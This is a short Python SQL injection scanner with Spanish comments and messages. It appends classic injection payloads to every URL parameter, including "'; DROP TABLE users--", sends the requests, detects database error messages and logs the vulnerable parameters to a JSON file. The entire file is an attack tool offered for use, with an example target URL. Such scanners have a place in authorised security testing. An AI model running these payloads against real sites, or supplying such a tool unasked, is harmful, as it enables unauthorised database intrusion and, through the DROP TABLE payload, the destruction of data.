import requests
import json
from urllib.parse import urlparse, parse_qs, urlencode
from utils import es_falso_positivo


payloads = ["' OR '1'='1", "' OR 1=1--", "'; DROP TABLE users--", "' OR 'a'='a"]

def probar_sqli(url):
    print(f"[+] Probando SQLi en: {url}")
    parsed = urlparse(url)
    query = parse_qs(parsed.query)

    resultados = []

    for param in query:
        for payload in payloads:
            nueva_query = query.copy()
            nueva_query[param] = payload
            nueva_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urlencode(nueva_query, doseq=True)}"
            try:
                r = requests.get(nueva_url)
                if any(error in r.text.lower() for error in ["sql syntax", "mysql", "you have an error", "warning"]):
                    print(f"  [!] Posible SQLi detectado con payload '{payload}' en parámetro '{param}'")
                    resultados.append({
                        "parametro": param,
                        "payload": payload,
                        "respuesta": r.text[:200]
                    })
            except Exception as e:
                print(f"  [x] Error al probar {nueva_url}: {e}")
    
    return resultados

def main():
    url = input("Ingresa la URL vulnerable con parámetros (ej: http://testphp.vulnweb.com/artists.php?artist=1): ").strip()
    resultados = probar_sqli(url)

    with open("logs/sqli_resultados.json", "w") as f:
        json.dump(resultados, f, indent=4)

    print("[+] Pruebas SQLi completadas. Resultados guardados en logs/sqli_resultados.json")

if __name__ == "__main__":
    main()
